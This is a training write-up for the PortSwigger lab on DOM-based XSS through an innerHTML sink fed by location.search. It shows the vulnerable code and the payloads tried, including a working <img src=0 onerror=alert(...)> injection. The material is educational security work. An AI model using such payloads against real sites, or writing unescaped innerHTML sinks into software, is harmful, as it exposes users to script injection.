---
title: "DOM XSS with innerHTML and location.search | PortSwigger"
description: >-
  DOM XSS with innerHTML and location.search notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DOM XSS with innerHTML and location.search

### DOM XSS in InnerHTML Sink Using Source location.search

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink" %}

DOM XSS Vulnerability in the blog search feature. The code recovers the value of `location.search` and inserts directly into the DOM via `innerHTML`, allowing JavaScript to be injected and run when the value comes from the URL.

<figure><img src="../../.gitbook/assets/{444963A0-370C-4F85-93C2-2326197EB4F0}.png" alt=""><figcaption></figcaption></figure>

**Extract from code observed**

```javascript
function doSearchQuery(query) {
    document.getElementById('searchMessage').innerHTML = query;
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query) {
    doSearchQuery(query);
}
```

**Payloads tested**

* Simple payload (not interpreted): /
`<script>alert("XSS")</script>`
* Test to insert an image element:/
`<img src="test"</img>`/
(this does not trigger script execution since no event attribute is present)

<figure><img src="../../.gitbook/assets/{50C1DB2A-BBDD-44E0-928A-257F04334961}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{24AED474-87F4-494A-AF22-B2D9ACC0341F}.png" alt=""><figcaption></figcaption></figure>

Force loading error to trigger a `onerror` handler:/
`<img src=0 onerror=alert("XSS")>` /
(This payload uses the `onerror` event attribute to run `alert` when image loading fails)

```javascript
<img src=0 onerror=alert("xss")>
```

<figure><img src="../../.gitbook/assets/{3A8EB142-F97F-4D96-9104-AFF814B2380C}.png" alt=""><figcaption></figcaption></figure>

The script directly affects `innerHTML` with the `search` value of the URL; Therefore, HTML fragments containing event handlers (e.g. `onerror`) or executable tags may lead to code execution. The `<img src=0 onerror=alert("XSS")>` payload causes a loading error and runs `alert("XSS")`, demonstrating the DOM XSS vulnerability.
